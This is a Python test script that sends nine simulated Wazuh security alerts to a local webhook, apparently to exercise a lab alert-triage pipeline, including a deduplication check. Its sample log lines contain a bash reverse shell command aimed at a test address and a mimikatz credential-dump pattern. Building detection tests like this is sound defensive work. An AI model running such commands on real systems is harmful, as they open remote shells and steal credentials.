"""Send 9 realistic Wazuh-style simulated alerts to the local webhook.

All alerts are synthetic lab inputs (RFC 5737 test addresses or the
192.168.56.0/24 host-only lab network). No real host is contacted.
"""
from __future__ import annotations

import json
import time
from datetime import datetime, timezone

import requests

URL = "http://127.0.0.1:8000/webhook/wazuh"


def now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S+00:00")


def alert(rule_id: str, level: int, description: str, agent: str,
          agent_ip: str, srcip: str, srcport: int, dstip: str,
          dstport: int, full_log: str) -> dict:
    return {
        "timestamp": now(),
        "rule": {"level": level, "description": description, "id": rule_id},
        "agent": {"name": agent, "ip": agent_ip},
        "data": {"srcip": srcip, "srcport": srcport, "dstip": dstip, "dstport": dstport},
        "full_log": full_log,
    }


def main() -> None:
    items = [
        alert("5710", 12, "SSH brute force: 50 failed logins in 60s for user root",
              "web01", "192.168.56.10", "203.0.113.50", 49152, "192.168.56.10", 22,
              "sshd[1842]: Failed password for invalid user root from 203.0.113.50 port 49152 ssh2 "
              "(50 failed logins in 60 seconds)"),
        alert("200121", 10, "Port scan detected: 200 ports scanned",
              "web01", "192.168.56.10", "203.0.113.51", 49210, "192.168.56.10", 0,
              "iptables: IN=eth0 SRC=203.0.113.51 DST=192.168.56.10 200 distinct destination ports scanned"),
        alert("5715", 14, "Reverse shell command detected",
              "web01", "192.168.56.10", "203.0.113.52", 49331, "192.168.56.10", 4444,
              "bash -i >& /dev/tcp/203.0.113.52/4444 0>&1"),
        alert("5402", 5, "Legitimate sudo command executed",
              "web01", "192.168.56.10", "192.168.56.10", 0, "192.168.56.10", 0,
              "sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/systemctl restart nginx"),
        alert("200101", 11, "Authorized vulnerability scanner activity",
              "lab-scanner", "192.168.56.200", "192.168.56.200", 50000, "192.168.56.10", 443,
              "Authorized Nmap scan from allowlisted scanner 192.168.56.200 (scheduled weekly assessment)"),
        alert("200202", 11, "Suspicious DNS exfiltration: 500 queries to one external domain in 30s",
              "web01", "192.168.56.10", "192.168.56.10", 53120, "198.51.100.53", 53,
              "dns-query: 500 TXT lookups to exfil.example.test in 30 seconds from 192.168.56.10"),
        alert("91511", 15, "Credential dump attempt: sekurlsa::logonpasswords",
              "win-dc01", "192.168.56.20", "203.0.113.54", 49400, "192.168.56.20", 0,
              "Windows Security log: mimikatz.exe sekurlsa::logonpasswords pattern detected in LSASS access"),
        None,  # duplicate of alert 1 (same rule.id + srcip within 10s)
        alert("200110", 12, "Authorized monitoring service discovery",
              "monitor01", "192.168.56.201", "192.168.56.201", 51000, "192.168.56.10", 22,
              "Authorized monitoring service 192.168.56.201 performing host discovery on lab segment"),
    ]
    items[7] = dict(items[0])  # exact duplicate content, new timestamp

    for index, payload in enumerate(items, start=1):
        try:
            response = requests.post(URL, json=payload, timeout=10)
            print(f"SENT {index}/9: HTTP {response.status_code} {response.text.strip()}")
        except Exception as exc:
            print(f"FAIL {index}/9: {exc}")
        time.sleep(0.3)


if __name__ == "__main__":
    main()
